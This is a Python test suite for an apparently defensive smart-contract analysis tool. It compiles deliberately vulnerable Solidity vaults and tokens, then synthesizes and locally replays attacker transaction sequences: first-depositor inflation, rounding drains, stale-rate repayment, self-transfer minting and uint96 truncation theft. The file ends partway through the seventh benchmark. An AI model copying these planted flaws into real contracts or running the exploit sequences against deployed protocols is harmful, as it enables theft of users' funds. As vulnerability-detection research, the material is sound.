#!/usr/bin/env python3
"""
algevm 8-Benchmark Real-Bytecode End-to-End Verification Suite.

ZERO hand-written Z3 contract models: every benchmark either compiles real Solidity
with solar.exe or loads real archived Ethereum block 25,583,087 mainnet bytecodes,
lifts them via SymbolicEVM + MultiContractStitcher, runs the 6 Algebraic Reducers,
replays every witness bit-for-bit on ConcreteEVM, and checks the 5 Payability Gates.
"""

from __future__ import annotations

import pathlib
import re
import sys
import tempfile
import time

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent.parent))

if __name__ == "__main__" and "--precompile" in sys.argv:
    from algevm.compiler import compile_solidity as _pre_compile
    _txt = pathlib.Path(__file__).read_text(encoding="utf-8")
    _src_blocks = re.findall(r'src(?:_[a-z])?\s*=\s*"""(.*?)""".*?compile_solidity\(\{"([^"]+)":\s*src(?:_[a-z])?\}', _txt, flags=re.S)
    for _code, _fname in _src_blocks:
        _arts = _pre_compile({_fname: _code})
        print(f"Pre-compiled {_fname}: {list(_arts.keys())}")
    print(f"Cached {len(_src_blocks)} Solidity benchmark suites natively via solar.exe.")
    raise SystemExit(0)

import z3

from algevm.auditor import SeamAuditor
from algevm.compiler import (
    abi_encode,
    artifact_from_raw_bytecode,
    compile_solidity,
    load_offline_sky_m2_snapshot,
    mapping2_slot,
    mapping_slot,
    pad_bytes32,
)
from algevm.concrete_evm import ConcreteEVM
from algevm.continuum_bridge import (
    export_payability_to_prosecutor_record,
    export_proof_judo_certificate,
    write_continuum_bundle,
)
from algevm.gates import (
    evaluate_payability_gates,
    extract_concrete_txs_from_model,
    replay_and_differential_check,
)
from algevm.reducers import (
    AliasingAndStaleViewProber,
    BoundaryRegimeStraddler,
    CommutatorAndMultiActorSolver,
    FeasibilityCliffInverter,
    ReentrancyProber,
    RoundingAmplificationReducer,
    UnsatCoreProofJudo,
)
from algevm.stitcher import MultiContractStitcher
from algevm.sym_evm import K64, SymbolicEVM, bv
from algevm.types import ConcreteTx, RAY, WAD

M2_MAINNET_ROOT = pathlib.Path(
    "/mnt/c/Users/omara/.gemini/antigravity/brain/"
    "8653e16e-841e-416c-96ce-6820eca3ef82/scratch/unpacked/mainnet"
)

ATTACKER = 0x000000000000000000000000A77AC00000000000000000000000000000000001 & ((1 << 160) - 1)
VICTIM   = 0x000000000000000000000000B1C7100000000000000000000000000000000002 & ((1 << 160) - 1)
DEPLOYER = 0x000000000000000000000000DEDE000000000000000000000000000000000003 & ((1 << 160) - 1)


# =============================================================================
# BENCHMARK 1: ERC-4626 First-Depositor Inflation / Donation Theft (2 Contracts)
# =============================================================================
def test_benchmark_1_erc4626_inflation():
    t0 = time.perf_counter()
    src = """
    pragma solidity ^0.8.20;
    contract SimpleToken {
        mapping(address => uint256) public balanceOf;
        mapping(address => mapping(address => uint256)) public allowance;
        function mint(address to, uint256 amt) external { balanceOf[to] += amt; }
        function approve(address sp, uint256 amt) external returns (bool) {
            allowance[msg.sender][sp] = amt;
            return true;
        }
        function transfer(address to, uint256 amt) external returns (bool) {
            require(balanceOf[msg.sender] >= amt, "Token/bal");
            balanceOf[msg.sender] -= amt;
            balanceOf[to] += amt;
            return true;
        }
        function transferFrom(address from, address to, uint256 amt) external returns (bool) {
            require(balanceOf[from] >= amt, "Token/bal");
            require(allowance[from][msg.sender] >= amt, "Token/allow");
            balanceOf[from] -= amt;
            balanceOf[to] += amt;
            return true;
        }
    }
    contract NaiveVault {
        SimpleToken public immutable asset;
        uint256 public totalSupply;
        mapping(address => uint256) public shares;
        constructor(address _asset) { asset = SimpleToken(_asset); }
        function deposit(uint256 assets) external returns (uint256 s) {
            require(assets > 0, "Vault/zero");
            uint256 bal = asset.balanceOf(address(this));
            if (totalSupply == 0) {
                s = assets;
            } else {
                s = (assets * totalSupply) / bal;
            }
            require(asset.transferFrom(msg.sender, address(this), assets), "Vault/tf");
            totalSupply += s;
            shares[msg.sender] += s;
        }
        function redeem(uint256 s) external returns (uint256 assets) {
            require(s > 0 && shares[msg.sender] >= s, "Vault/shares");
            uint256 bal = asset.balanceOf(address(this));
            assets = (s * bal) / totalSupply;
            shares[msg.sender] -= s;
            totalSupply -= s;
            require(asset.transfer(msg.sender, assets), "Vault/t");
        }
    }
    """
    arts = compile_solidity({"ERC4626.sol": src})
    evm = ConcreteEVM()
    tok_addr = evm.deploy_artifact(arts["SimpleToken"], DEPLOYER)
    vault_addr = evm.deploy_artifact(arts["NaiveVault"], DEPLOYER, [tok_addr])

    # Seed clean opening: attacker & victim each have 20_000 tokens and approved vault
    bal_slot = arts["SimpleToken"].slot_of("balanceOf").slot
    all_slot = arts["SimpleToken"].slot_of("allowance").slot
    init_tok_bal = 20_000
    for u in (ATTACKER, VICTIM):
        evm.sset(tok_addr, mapping_slot(u, bal_slot), init_tok_bal)
        evm.sset(tok_addr, mapping2_slot(u, vault_addr, all_slot), (1 << 255))

    stitcher = MultiContractStitcher(
        {tok_addr: arts["SimpleToken"], vault_addr: arts["NaiveVault"]},
        initial_concrete_storage={tok_addr: dict(evm.storage[tok_addr]), vault_addr: dict(evm.storage[vault_addr])},
    )

    # 4-tx multi-actor template: attacker deposit -> attacker donate -> victim deposit(10000) -> attacker redeem
    d_att = z3.BitVec("d_att", 256)
    donate = z3.BitVec("donate", 256)
    r_att = z3.BitVec("r_att", 256)
    tx_specs = [
        {"target": "NaiveVault", "sig": "deposit(uint256)", "caller": ATTACKER, "args": [d_att]},
        {"target": "SimpleToken", "sig": "transfer(address,uint256)", "caller": ATTACKER, "args": [bv(vault_addr), donate]},
        {"target": "NaiveVault", "sig": "deposit(uint256)", "caller": VICTIM, "args": [bv(10_000)]},
        {"target": "NaiveVault", "sig": "redeem(uint256)", "caller": ATTACKER, "args": [r_att]},
    ]

    att_bal_key = K64(bv(ATTACKER), bv(bal_slot))
    vic_bal_key = K64(bv(VICTIM), bv(bal_slot))
    ts_slot = arts["NaiveVault"].slot_of("totalSupply").slot

    def obj(tr, comp):
        att_before = comp.to_int(tr.storage_at(tok_addr, att_bal_key, initial=True))
        att_after = comp.to_int(tr.storage_at(tok_addr, att_bal_key, initial=False))
        return att_after >= att_before + 5_000  # Extract >= 5,000 from victim's 10,000!

    def prems(tr, comp):
        return [
            comp.to_int(d_att) >= 1,
            comp.to_int(d_att) <= 10,
            comp.to_int(donate) >= 1,
            comp.to_int(donate) <= 15_000,
            comp.to_int(r_att) == comp.to_int(d_att),
            comp.to_int(tr.storage_at(vault_addr, ts_slot, initial=True)) == 0,
            comp.to_int(tr.storage_at(tok_addr, K64(bv(vault_addr), bv(bal_slot)), initial=True)) == 0,
            comp.to_int(tr.storage_at(tok_addr, att_bal_key, initial=True)) == init_tok_bal,
            comp.to_int(tr.storage_at(tok_addr, vic_bal_key, initial=True)) == init_tok_bal,
            comp.to_int(tr.storage_at(tok_addr, K64(bv(vault_addr), K64(bv(ATTACKER), bv(all_slot))), initial=True)) == (1 << 255),
            comp.to_int(tr.storage_at(tok_addr, K64(bv(vault_addr), K64(bv(VICTIM), bv(all_slot))), initial=True)) == (1 << 255),
        ]

    res = CommutatorAndMultiActorSolver.synthesize_multi_actor_attack(stitcher, tx_specs, objective=obj, premises=prems)
    assert res["sat"], "Benchmark 1 failed to synthesize ERC-4626 inflation theft!"

    txs = extract_concrete_txs_from_model(res["trace"], res["model"], res["compiler"])
    watch = [
        (tok_addr, mapping_slot(ATTACKER, bal_slot)),
        (tok_addr, mapping_slot(VICTIM, bal_slot)),
        (tok_addr, mapping_slot(vault_addr, bal_slot)),
        (vault_addr, ts_slot),
    ]
    tx_res, exact, _ = replay_and_differential_check(
        evm, txs, trace=res["trace"], model=res["model"], compiler=res["compiler"], watch_slots=watch
    )
    att_gain = evm.sget(tok_addr, mapping_slot(ATTACKER, bal_slot)) - init_tok_bal
    vic_delta = evm.sget(tok_addr, mapping_slot(VICTIM, bal_slot)) - init_tok_bal
    verdict = evaluate_payability_gates(
        txs=txs, tx_results=tx_res, symbolic_concrete_exact=exact,
        privileged_addresses={DEPLOYER}, contract_addresses={tok_addr, vault_addr},
        attacker_net_delta=att_gain, victim_net_delta=vic_delta,
        gas_cost_in_asset=1, min_material_gain=5_000, min_victim_loss=5_000,
    )
    assert verdict.passed and verdict.classification == "PAYABLE_CRITICAL"
    print(f"[PASS B1] ERC-4626 Inflation Theft ({(time.perf_counter()-t0)*1000:.0f}ms): att_gain=+{att_gain}, vic_delta={vic_delta}, exact={exact}, verdict={verdict.classification}")


# =============================================================================
# BENCHMARK 2: n-Step Rounding Amplification Drain vs. Certified Monotone Safe
# =============================================================================
def test_benchmark_2_rounding_amplification():
    t0 = time.perf_counter()
    src = """
    pragma solidity ^0.8.20;
    contract RoundingLeakVault {
        uint256 public totalAssets;
        uint256 public totalSupply;
        mapping(address => uint256) public shares;
        mapping(address => uint256) public cash;
        function deposit(uint256 amt) external {
            require(amt > 0 && cash[msg.sender] >= amt, "dep");
            // BUG: rounds UP shares in favor of depositor!
            uint256 s = (amt * totalSupply + totalAssets - 1) / totalAssets;
            require(s > 0, "zeroS");
            cash[msg.sender] -= amt;
            totalAssets += amt;
            totalSupply += s;
            shares[msg.sender] += s;
        }
        function withdraw(uint256 s) external {
            require(s > 0 && shares[msg.sender] >= s, "wd");
            // BUG: rounds UP in favor of withdrawer!
            uint256 amt = (s * totalAssets + totalSupply - 1) / totalSupply;
            require(amt <= totalAssets, "insolvent");
            shares[msg.sender] -= s;
            totalSupply -= s;
            totalAssets -= amt;
            cash[msg.sender] += amt;
        }
    }
    contract SafeMonotoneVault {
        uint256 public totalAssets;
        uint256 public totalSupply;
        mapping(address => uint256) public shares;
        mapping(address => uint256) public cash;
        function deposit(uint256 amt) external {
            require(amt > 0 && cash[msg.sender] >= amt, "dep");
            uint256 s = (amt * totalSupply) / totalAssets;
            require(s > 0, "zeroS");
            cash[msg.sender] -= amt;
            totalAssets += amt;
            totalSupply += s;
            shares[msg.sender] += s;
        }
        function withdraw(uint256 s) external {
            require(s > 0 && shares[msg.sender] >= s, "wd");
            uint256 amt = (s * totalAssets) / totalSupply;
            shares[msg.sender] -= s;
            totalSupply -= s;
            totalAssets -= amt;
            cash[msg.sender] += amt;
        }
    }
    """
    arts = compile_solidity({"Rounding.sol": src})
    # 2A: Vulnerable vault — lift directly from bytecode & prove 1-step rounding profit + n-step drain!
    evm = ConcreteEVM()
    v_addr = evm.deploy_artifact(arts["RoundingLeakVault"], DEPLOYER)
    ta_sl = arts["RoundingLeakVault"].slot_of("totalAssets").slot
    ts_sl = arts["RoundingLeakVault"].slot_of("totalSupply").slot
    sh_sl = arts["RoundingLeakVault"].slot_of("shares").slot
    ca_sl = arts["RoundingLeakVault"].slot_of("cash").slot

    # Live-like pool: totalAssets = 10_000_003, totalSupply = 10_000_000 (non-integer share ratio!)
    evm.sset(v_addr, ta_sl, 10_000_003)
    evm.sset(v_addr, ts_sl, 10_000_000)
    evm.sset(v_addr, mapping_slot(ATTACKER, ca_sl), 1_000_000)

    stitcher = MultiContractStitcher({v_addr: arts["RoundingLeakVault"]})
    dep_amt = z3.BitVec("dep_amt", 256)
    wd_sh = z3.BitVec("wd_sh", 256)
    cash_key = K64(bv(ATTACKER), bv(ca_sl))
    sh_key = K64(bv(ATTACKER), bv(sh_sl))

    leak = RoundingAmplificationReducer.probe_roundtrip_leak(
        stitcher,
        entry_tx={"target": "RoundingLeakVault", "sig": "deposit(uint256)", "caller": ATTACKER, "args": [dep_amt]},
        exit_tx={"target": "RoundingLeakVault", "sig": "withdraw(uint256)", "caller": ATTACKER, "args": [wd_sh]},
        net_gain_bv=lambda tr: (tr.storage_at(v_addr, cash_key, initial=True), tr.storage_at(v_addr, cash_key, initial=False)),
        extra_premises=lambda tr, c: [
            c.to_int(tr.storage_at(v_addr, ta_sl, initial=True)) == 10_000_003,
            c.to_int(tr.storage_at(v_addr, ts_sl, initial=True)) == 10_000_000,
            c.to_int(tr.storage_at(v_addr, cash_key, initial=True)) == 1_000_000,
            c.to_int(tr.storage_at(v_addr, sh_key, initial=True)) == 0,
            c.to_int(dep_amt) <= 1000,
            c.to_int(tr.storage_at(v_addr, sh_key, initial=False)) == 0,  # Full roundtrip exit!
        ],
    )
    assert leak["sat"] and leak["delta"] >= 1, f"Expected rounding leak, got {leak}"

    txs = extract_concrete_txs_from_model(leak["trace"], leak["model"], leak["compiler"])
    tx_res, exact, _ = replay_and_differential_check(
        evm, txs, trace=leak["trace"], model=leak["model"], compiler=leak["compiler"],
        watch_slots=[(v_addr, mapping_slot(ATTACKER, ca_sl)), (v_addr, ta_sl), (v_addr, ts_sl)],
    )
    assert exact and evm.sget(v_addr, mapping_slot(ATTACKER, ca_sl)) > 1_000_000

    # Run algebraic n-step amplification reducer AND 3-size lattice rounding spectrum check!
    amp_ok = RoundingAmplificationReducer.analyze_n_step_amplification(
        per_step_leak=leak["delta"] * 1000, initial_pool_tvl=10_000_000, gas_cost_per_step=10, target_profit=100_000
    )
    amp_dust = RoundingAmplificationReducer.analyze_n_step_amplification(
        per_step_leak=1, initial_pool_tvl=10_000_000, gas_cost_per_step=50, target_profit=100_000
    )
    assert amp_ok.status == "AMPLIFIED_MATERIAL" and amp_dust.status == "BOUNDED_DUST"
    syb = RoundingAmplificationReducer.optimize_sybil_split_3size(divisor_d=7, multiplier_I=10, total_X=100, n_parts=40, box_u=10)
    assert syb["max_total_residue"] > syb["single_call_residue"]

    # 2B: SafeMonotoneVault — UnsatCoreProofJudo certifies UNSAT with 3-Check Vacuity Guard!
    evm_s = ConcreteEVM()
    sv_addr = evm_s.deploy_artifact(arts["SafeMonotoneVault"], DEPLOYER)
    st_safe = MultiContractStitcher({sv_addr: arts["SafeMonotoneVault"]})
    safe_traces = st_safe.compose_sequence([
        {"target": "SafeMonotoneVault", "sig": "deposit(uint256)", "caller": ATTACKER, "args": [z3.BitVec("sd", 256)]},
        {"target": "SafeMonotoneVault", "sig": "withdraw(uint256)", "caller": ATTACKER, "args": [z3.BitVec("sw", 256)]},
    ])
    judo = UnsatCoreProofJudo.diagnose(
        safe_traces[0],
        objective=lambda tr, c: c.to_int(tr.storage_at(sv_addr, cash_key, initial=False)) > c.to_int(tr.storage_at(sv_addr, cash_key, initial=True)),
        premises=lambda tr, c: [
            c.to_int(tr.storage_at(sv_addr, ta_sl, initial=True)) >= 100,
            c.to_int(tr.storage_at(sv_addr, ta_sl, initial=True)) <= 10**18,
            c.to_int(tr.storage_at(sv_addr, ts_sl, initial=True)) >= 100,
            c.to_int(tr.storage_at(sv_addr, ts_sl, initial=True)) <= 10**18,
            c.to_int(tr.storage_at(sv_addr, sh_key, initial=True)) == 0,
            c.to_int(tr.storage_at(sv_addr, sh_key, initial=False)) == 0,
            c.to_int(tr.storage_at(sv_addr, cash_key, initial=True)) == 10**12,
        ],
    )
    assert judo.status == "UNSAT_CERTIFIED" and judo.vacuity_verified
    print(f"[PASS B2] Rounding Amplification vs Safe Monotone ({(time.perf_counter()-t0)*1000:.0f}ms): 1-step leak=+{leak['delta']}, n_req={amp_ok.n_steps_required}, 3-size max={syb['max_total_residue']} vs 1-call={syb['single_call_residue']}, SafeVault={judo.status}")


# =============================================================================
# BENCHMARK 3: Universal Feasibility-Cliff / Permanent Exit Deadlock (exists s, forall u)
# =============================================================================
def test_benchmark_3_feasibility_cliff():
    t0 = time.perf_counter()
    src = """
    pragma solidity ^0.8.20;
    contract DustCDP {
        uint256 public rate;
        uint256 public spot;
        uint256 public dust;
        uint256 public ink;
        uint256 public art;
        function setPositiveDebt(uint256 newArt) external {
            require(newArt > 0, "CDP/zero");
            uint256 tab = newArt * rate;
            require(tab >= dust, "CDP/dust");
            require(tab <= ink * spot, "CDP/not-safe");
            art = newArt;
        }
    }
    """
    arts = compile_solidity({"DustCDP.sol": src})
    cdp = arts["DustCDP"]
    sym = SymbolicEVM()
    fs = sym.lift_function(cdp, "setPositiveDebt(uint256)")
    r_sl, sp_sl, du_sl, ink_sl = (cdp.slot_of(k).slot for k in ("rate", "spot", "dust", "ink"))

    # Use realistic discrete rates where continuous ink*spot >= dust yet [n_min, n_max] is EMPTY!
    dead = FeasibilityCliffInverter.find_universal_deadlock(
        fs,
        user_arg_index=0,
        u_min=1,
        u_max=10**9,
        state_premises=lambda ps, c: [
            c.to_int(z3.Select(ps.storage_in, bv(r_sl))) == 1158,
            c.to_int(z3.Select(ps.storage_in, bv(sp_sl))) == 20,
            c.to_int(z3.Select(ps.storage_in, bv(du_sl))) == 30_000,
            # Continuous collateral coverage HOLDS (ink * spot >= dust) yet NO integer newArt exists!
            c.to_int(z3.Select(ps.storage_in, bv(ink_sl))) * 20 >= 30_000,
            c.to_int(z3.Select(ps.storage_in, bv(ink_sl))) <= 2_000,
        ],
    )
    assert dead["sat"], f"Benchmark 3 failed to synthesize A6 feasibility cliff: {dead}"
    m, c, rp = dead["model"], dead["compiler"], dead["ref_path"]
    ink_val = m.eval(c.to_int(z3.Select(rp.storage_in, bv(ink_sl))), model_completion=True).as_long()
    assert ink_val * 20 >= 30_000

    # Verify concretely on ConcreteEVM across the entire neighborhood around floor(dust/rate)
    evm = ConcreteEVM()
    addr = evm.deploy_artifact(cdp, DEPLOYER)
    evm.sset(addr, r_sl, 1158)
    evm.sset(addr, sp_sl, 20)
    evm.sset(addr, du_sl, 30_000)
    evm.sset(addr, ink_sl, ink_val)
    for cand in range(1, 50):
        tr = evm.tx(VICTIM, addr, abi_encode("setPositiveDebt(uint256)", [cand]))
        assert not tr.ok, f"Expected revert for newArt={cand} at dead-zone ink={ink_val}"
    print(f"[PASS B3] Universal Feasibility-Cliff Deadlock ({(time.perf_counter()-t0)*1000:.0f}ms): mode={dead['mode']}, ink={ink_val} (ink*spot={ink_val*20} >= dust=30000, yet ALL newArt>0 revert!)")


# =============================================================================
# BENCHMARK 4: Cross-Contract Stale-Index / Undripped Accrual Arbitrage
# =============================================================================
def test_benchmark_4_stale_accrual():
    t0 = time.perf_counter()
    src = """
    pragma solidity ^0.8.20;
    contract RateEngine {
        uint256 public rate;
        uint256 public rho;
        uint256 public perSec;
        constructor() { rate = 1e18; rho = 1000; perSec = 1e15; }
        function drip() external returns (uint256) {
            if (block.timestamp > rho) {
                rate += (block.timestamp - rho) * perSec;
                rho = block.timestamp;
            }
            return rate;
        }
    }
    contract LendingPool {
        RateEngine public immutable engine;
        mapping(address => uint256) public debtArt;
        mapping(address => uint256) public cash;
        constructor(address _e) { engine = RateEngine(_e); }
        // BUG: repay() reads stale engine.rate() WITHOUT calling engine.drip()!
        function repayAll() external returns (uint256 paid) {
            uint256 art = debtArt[msg.sender];
            require(art > 0, "no-debt");
            uint256 r = engine.rate();
            paid = (art * r) / 1e18;
            require(cash[msg.sender] >= paid, "no-cash");
            cash[msg.sender] -= paid;
            debtArt[msg.sender] = 0;
        }
    }
    """
    arts = compile_solidity({"StaleRate.sol": src})
    evm = ConcreteEVM(timestamp=1000)
    eng_addr = evm.deploy_artifact(arts["RateEngine"], DEPLOYER)
    pool_addr = evm.deploy_artifact(arts["LendingPool"], DEPLOYER, [eng_addr])
    art_sl = arts["LendingPool"].slot_of("debtArt").slot
    cash_sl = arts["LendingPool"].slot_of("cash").slot
    evm.sset(pool_addr, mapping_slot(ATTACKER, art_sl), 1000)
    evm.sset(pool_addr, mapping_slot(ATTACKER, cash_sl), 10_000)

    stitcher = MultiContractStitcher(
        {eng_addr: arts["RateEngine"], pool_addr: arts["LendingPool"]},
        initial_concrete_storage={eng_addr: dict(evm.storage[eng_addr]), pool_addr: dict(evm.storage[pool_addr])},
    )
    att_cash = K64(bv(ATTACKER), bv(cash_sl))
    ts_future = z3.BitVec("ts_future", 256)

    stale_res = AliasingAndStaleViewProber.probe_stale_accrual(
        stitcher,
        accrue_tx={"target": "RateEngine", "sig": "drip()", "caller": ATTACKER, "args": [], "dt": ts_future},
        action_tx={"target": "LendingPool", "sig": "repayAll()", "caller": ATTACKER, "args": [], "dt": ts_future},
        metric_bv=lambda tr: tr.storage_at(pool_addr, att_cash, initial=False),
        extra_premises=lambda st_tr, fr_tr, c: [
            c.to_int(st_tr.steps[0].timestamp) >= 1100,
            c.to_int(st_tr.steps[0].timestamp) <= 2000,
        ],
    )
    assert stale_res["sat"] and stale_res["stale_val"] > stale_res["fresh_val"]

    # Replay BOTH stale and fresh traces bit-for-bit on ConcreteEVM
    ts_val = stale_res["model"].eval(stale_res["compiler"].to_int(stale_res["stale_trace"].steps[0].timestamp), model_completion=True).as_long()
    snap = evm.snapshot()
    r_stale = evm.tx(ATTACKER, pool_addr, abi_encode("repayAll()", []), timestamp=ts_val)
    paid_stale = int.from_bytes(r_stale.return_data, "big")
    evm.restore(snap)
    assert evm.tx(ATTACKER, eng_addr, abi_encode("drip()", []), timestamp=ts_val).ok
    r_fresh = evm.tx(ATTACKER, pool_addr, abi_encode("repayAll()", []), timestamp=ts_val)
    paid_fresh = int.from_bytes(r_fresh.return_data, "big")
    assert paid_fresh > paid_stale
    print(f"[PASS B4] Cross-Contract Stale-Index Arbitrage ({(time.perf_counter()-t0)*1000:.0f}ms): dt={ts_val-1000}s, paid_stale={paid_stale} vs paid_fresh={paid_fresh} (saved {paid_fresh-paid_stale}!)")


# =============================================================================
# BENCHMARK 5: Symbolic Aliasing Detection + 5-Gate Self-Burn Kill vs Real Theft
# =============================================================================
def test_benchmark_5_aliasing_and_self_burn_gate():
    t0 = time.perf_counter()
    # 5A: Real compiled BuggyAliasToken (cached balFrom/balTo -> self-transfer doubles balance!)
    src = """
    pragma solidity ^0.8.20;
    contract BuggyAliasToken {
        mapping(address => uint256) public balanceOf;
        function transfer(address to, uint256 amt) external returns (bool) {
            uint256 bf = balanceOf[msg.sender];
            uint256 bt = balanceOf[to];
            require(bf >= amt && amt > 0, "bal");
            balanceOf[msg.sender] = bf - amt;
            balanceOf[to] = bt + amt;
            return true;
        }
    }
    """
    arts = compile_solidity({"BuggyAlias.sol": src})
    evm = ConcreteEVM()
    tok = evm.deploy_artifact(arts["BuggyAliasToken"], DEPLOYER)
    bsl = arts["BuggyAliasToken"].slot_of("balanceOf").slot
    sym = SymbolicEVM()
    fs = sym.lift_function(arts["BuggyAliasToken"], "transfer(address,uint256)", fixed_address=tok)

    def bal_conservation(ps, c):
        # Total balance of {caller, arg0}: when caller == arg0, single slot must stay unchanged!
        k_from = K64(ps.caller_sym, bv(bsl))
        before = c.to_int(z3.Select(ps.storage_in, k_from))
        after = c.to_int(z3.Select(ps.storage_out, k_from))
        return before, after

    hits = AliasingAndStaleViewProber.probe_address_aliasing(
        arts["BuggyAliasToken"],
        fs,
        slot_sum_conservation=bal_conservation,
        extra_premises=lambda ps, c: [
            c.to_int(ps.caller_sym) == ATTACKER,
            c.to_int(z3.Select(ps.storage_in, K64(ps.caller_sym, bv(bsl)))) == 10**18,
            c.to_int(ps.arg_syms[1]) == 10**18,
        ],
    )
    self_hits = [h for h in hits if h["alias"] == "caller == arg0" and h["after"] > h["before"]]
    assert self_hits, f"Expected caller==arg0 self-mint hit, got {hits}"
    # Concrete EVM replay + 5-Gate Payability -> PAYABLE_CRITICAL!
    evm.sset(tok, mapping_slot(ATTACKER, bsl), 10**18)
    tx = ConcreteTx(ATTACKER, tok, abi_encode("transfer(address,uint256)", [ATTACKER, 10**18]))
    r5a = evm.tx(tx.caller, tx.target, tx.calldata)
    assert r5a.ok and evm.sget(tok, mapping_slot(ATTACKER, bsl)) == 2 * 10**18
    v5a = evaluate_payability_gates(
        txs=[tx], tx_results=[r5a], symbolic_concrete_exact=True,
        privileged_addresses={DEPLOYER}, contract_addresses={tok},
        attacker_net_delta=10**18, victim_net_delta=0, gas_cost_in_asset=10**14, min_material_gain=10**17,
    )
    assert v5a.passed and v5a.classification == "PAYABLE_CRITICAL"

    # 5B: Real M2 Sky LOCKSTAKE_ENGINE.free(alice, 0, LOCKSTAKE_ENGINE, 1e18) -> 5-Gate MUST KILL as KILLED_SELF_BURN!
    m2 = load_offline_sky_m2_snapshot(M2_MAINNET_ROOT)
    evm_m2 = ConcreteEVM()
    addrs = evm_m2.load_sky_m2(m2)
    eng, sky, lssky, vat = addrs["LOCKSTAKE_ENGINE"], addrs["SKY"], addrs["LOCKSTAKE_SKY"], addrs["MCD_VAT"]
    urn = 0xBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB
    evm_m2.sset(eng, mapping_slot(ATTACKER, 2), 1)
    evm_m2.sset(eng, mapping2_slot(ATTACKER, 0, 3), urn)
    evm_m2.sset(eng, mapping_slot(urn, 4), ATTACKER)
    evm_m2.sset(vat, mapping2_slot(pad_bytes32("LSEV2-SKY-A"), urn, 3), WAD)
    evm_m2.sset(vat, mapping2_slot(urn, eng, 1), 1)
    evm_m2.sset(lssky, mapping_slot(urn, 2), WAD)
    evm_m2.sset(lssky, mapping2_slot(urn, eng, 3), (1 << 256) - 1)
    sky_before = evm_m2.sget(sky, mapping_slot(eng, 2))
    ls_before = evm_m2.sget(lssky, 1)
    tx_free = ConcreteTx(ATTACKER, eng, abi_encode("free(address,uint256,address,uint256)", [ATTACKER, 0, eng, WAD]))
    r5b = evm_m2.tx(tx_free.caller, tx_free.target, tx_free.calldata)
    assert r5b.ok and evm_m2.sget(sky, mapping_slot(eng, 2)) == sky_before and evm_m2.sget(lssky, 1) == ls_before - WAD
    # Attacker lost 1 SKY (burned own lsSKY, received 0 SKY), victim lost 0 -> KILLED_SELF_BURN!
    v5b = evaluate_payability_gates(
        txs=[tx_free], tx_results=[r5b], symbolic_concrete_exact=True,
        contract_addresses=set(addrs.values()),
        attacker_net_delta=-WAD, victim_net_delta=0, gas_cost_in_asset=10**14,
    )
    assert (not v5b.passed) and v5b.classification == "KILLED_SELF_BURN"
    print(f"[PASS B5] Aliasing Theft vs Self-Burn Kill ({(time.perf_counter()-t0)*1000:.0f}ms): BuggyToken={v5a.classification} (+1e18), Sky.free(self)={v5b.classification}")


# =============================================================================
# BENCHMARK 6: Packed-Slot uint96 Narrow-Cast Truncation (BV256 Exactness)
# =============================================================================
def test_benchmark_6_uint96_truncation():
    t0 = time.perf_counter()
    src = """
    pragma solidity ^0.8.20;
    contract PackedVault {
        struct Acct { uint96 credit; uint160 owner; }
        mapping(address => Acct) public accts;
        mapping(address => uint256) public payout;
        function withdraw(uint256 amt) external {
            Acct memory a = accts[msg.sender];
            // BUG: silent uint96 truncation before credit check!
            uint96 deb = uint96(amt);
            require(a.credit >= deb && amt > 0, "credit");
            unchecked { a.credit -= deb; }
            accts[msg.sender] = a;
            payout[msg.sender] += amt;
        }
    }
    """
    arts = compile_solidity({"PackedVault.sol": src})
    evm = ConcreteEVM()
    addr = evm.deploy_artifact(arts["PackedVault"], DEPLOYER)
    acct_sl = arts["PackedVault"].slot_of("accts").slot
    pay_sl = arts["PackedVault"].slot_of("payout").slot
    # Seed attacker with tiny packed credit = 100, owner = ATTACKER
    packed_init = 100 | (ATTACKER << 96)
    evm.sset(addr, mapping_slot(ATTACKER, acct_sl), packed_init)

    stitcher = MultiContractStitcher({addr: arts["PackedVault"]})
    amt_bv = z3.BitVec("amt_trunc", 256)
    acct_key = K64(bv(ATTACKER), bv(acct_sl))
    pay_key = K64(bv(ATTACKER), bv(pay_sl))

    res = BoundaryRegimeStraddler.probe_bit_truncation_or_wrap(
        stitcher,
        [{"target": "PackedVault", "sig": "withdraw(uint256)", "caller": ATTACKER, "args": [amt_bv]}],
        bv_premises=lambda tr: [
            tr.storage_at(addr, acct_key, initial=True) == bv(packed_init),
            tr.storage_at(addr, pay_key, initial=True) == bv(0),
            z3.ULE(amt_bv, bv(1 << 100)),
        ],
        bv_objective=lambda tr: z3.UGT(tr.storage_at(addr, pay_key, initial=False), bv(10**24)),
    )
    assert res["sat"], "Benchmark 6 failed to catch uint96 truncation in BV256!"
    txs = extract_concrete_txs_from_model(res["trace"], res["model"])
    tx_res, exact, _ = replay_and_differential_check(
        evm, txs, trace=res["trace"], model=res["model"],
        watch_slots=[(addr, mapping_slot(ATTACKER, acct_sl)), (addr, mapping_slot(ATTACKER, pay_sl))],
    )
    stolen = evm.sget(addr, mapping_slot(ATTACKER, pay_sl))
    assert exact and stolen > 10**24
    v6 = evaluate_payability_gates(
        txs=txs, tx_results=tx_res, symbolic_concrete_exact=exact,
        privileged_addresses={DEPLOYER}, contract_addresses={addr},
        attacker_net_delta=stolen - 100, victim_net_delta=-(stolen - 100), min_material_gain=10**24,
    )
    assert v6.passed and v6.classification == "PAYABLE_CRITICAL"
    print(f"[PASS B6] Packed-Slot uint96 Truncation BV256 ({(time.perf_counter()-t0)*1000:.0f}ms): credit=100 -> payout={stolen} (2^96={1<<96}), exact={exact}")


# =============================================================================
# BENCHMARK 7: UnsatCoreProofJudo — 3-Check Vacuity + PC/Line Core + Guard Drop
# =============================================================================
def test_benchmark_7_proof_judo():
    t0 = time.perf_counter()
    src = """
    pragma solidity ^0.8.20;
    contract GuardedVault {
        uint256 public totalAssets;
        uint256 public totalShares;
        mapping(address => uint256) public shares;
        mapping(address => uint256) public cash;
        function exit(uint256 s) external {
            require(s > 0 && shares[msg.sender] >= s, "Vault/shares");
            require(totalAssets >= totalShares, "Vault/insolvent");
            uint256 out = s;
            shares[msg.sender] -= s;
            totalShares -= s;
            totalAssets -= out;
            cash[msg.sender] += out;
        }
    }
    """
    arts = compile_solidity({"GuardedVault.sol": src})
    gv = arts["GuardedVault"]
    evm = ConcreteEVM()
    addr = evm.deploy_artifact(gv, DEPLOYER)
    ta_sl, ts_sl, sh_sl, ca_sl = (gv.slot_of(k).slot for k in ("totalAssets", "totalShares", "shares", "cash"))
    stitcher = MultiContractStitcher({addr: gv})
    s_arg = z3.BitVec("s_exit", 256)
